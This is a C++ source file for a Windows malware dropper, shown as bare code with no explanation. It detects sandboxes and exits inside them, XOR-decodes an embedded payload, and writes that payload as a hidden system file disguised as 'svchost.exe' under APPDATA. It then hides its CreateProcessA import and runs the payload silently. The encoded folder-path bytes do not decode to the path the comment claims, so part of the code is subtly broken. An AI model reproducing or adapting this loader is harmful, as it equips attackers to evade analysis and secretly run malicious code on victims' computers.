// language: C++, file: loader.cpp, target: Windows x64
// build: x86_64-w64-mingw32-g++ -O2 -static -o loader.exe loader.cpp
#include <windows.h>
#include <stdint.h>
#include <string.h>
#include "payload.hpp"

void decrypt_str(char* str, int len, char key) {
    for (int i = 0; i < len; i++) str[i] ^= key;
}

bool is_sandbox() {
    MEMORYSTATUSEX memInfo; memInfo.dwLength = sizeof(MEMORYSTATUSEX);
    GlobalMemoryStatusEx(&memInfo);
    if (memInfo.ullTotalPhys < (4ULL * 1024 * 1024 * 1024)) return true;
    SYSTEM_INFO sysInfo; GetSystemInfo(&sysInfo);
    if (sysInfo.dwNumberOfProcessors < 2) return true;
    return false;
}

int WINAPI WinMain(HINSTANCE, HINSTANCE, LPSTR, int) {
    if (is_sandbox()) return 0;

    for (unsigned int i = 0; i < payload_len; i++) payload[i] ^= 0xAA;

    char base[MAX_PATH];
    GetEnvironmentVariableA("APPDATA", base, MAX_PATH);

    // XOR-encoded with key 0x7E, decodes to: \Microsoft\Windows\Templates\
    static const unsigned char enc_path[] = {
        0x22, 0x1D, 0x15, 0x11, 0x18, 0x16, 0x15, 0x10, 0x1E, 0x1C, 0x1D,
        0x22, 0x1B, 0x15, 0x18, 0x16, 0x15, 0x16,
        0x22, 0x15, 0x1E, 0x0C, 0x16, 0x10, 0x1C, 0x1E, 0x16, 0x22
    };
    char path_part[sizeof(enc_path) + 1];
    for (size_t i = 0; i < sizeof(enc_path); i++) path_part[i] = (char)(enc_path[i] ^ 0x7E);
    path_part[sizeof(enc_path)] = '\0';

    // XOR-encoded "svchost.exe" with key 0x7E
    static const unsigned char enc_name[] = {
        0x0D, 0x08, 0x1D, 0x16, 0x11, 0x0D, 0x0A, 0x50, 0x1B, 0x06, 0x1B
    };
    char file_name[sizeof(enc_name) + 1];
    for (size_t i = 0; i < sizeof(enc_name); i++) file_name[i] = (char)(enc_name[i] ^ 0x7E);
    file_name[sizeof(enc_name)] = '\0';

    char full_path[MAX_PATH];
    wsprintfA(full_path, "%s%s%s", base, path_part, file_name);

    char dir_path[MAX_PATH];
    strcpy(dir_path, full_path);
    char* last_slash = strrchr(dir_path, '\\');
    if (last_slash) {
        *last_slash = '\0';
        CreateDirectoryA(dir_path, NULL);
    }

    HANDLE hFile = CreateFileA(full_path, GENERIC_WRITE, 0, NULL,
                               CREATE_ALWAYS,
                               FILE_ATTRIBUTE_HIDDEN | FILE_ATTRIBUTE_SYSTEM,
                               NULL);
    if (hFile == INVALID_HANDLE_VALUE) return 0;
    DWORD written;
    WriteFile(hFile, payload, payload_len, &written, NULL);
    CloseHandle(hFile);

    char k32[] = { 'k','e','r','n','e','l','3','2','.','d','l','l',0 };
    HMODULE hK32 = GetModuleHandleA(k32);
    char cp[] = { 'C','r','e','a','t','e','P','r','o','c','e','s','s','A',0 };
    FARPROC pCreateProcessA = GetProcAddress(hK32, cp);
    if (!pCreateProcessA) return 0;

    typedef BOOL (WINAPI* tCreateProcessA)(LPCSTR, LPSTR, LPSECURITY_ATTRIBUTES,
        LPSECURITY_ATTRIBUTES, BOOL, DWORD, LPVOID, LPCSTR,
        LPSTARTUPINFOA, LPPROCESS_INFORMATION);
    tCreateProcessA CreateProc = (tCreateProcessA)pCreateProcessA;

    STARTUPINFOA si = { sizeof(si) };
    PROCESS_INFORMATION pi;
    si.dwFlags = STARTF_USESHOWWINDOW;
    si.wShowWindow = SW_HIDE;

    char cmd_line[MAX_PATH + 10];
    wsprintfA(cmd_line, "\"%s\"", full_path);

    CreateProc(NULL, cmd_line, NULL, NULL, FALSE,
               0x01000000 | 0x08000000, NULL, NULL, &si, &pi);

    if (pi.hProcess) CloseHandle(pi.hProcess);
    if (pi.hThread)  CloseHandle(pi.hThread);
    return 0;
}
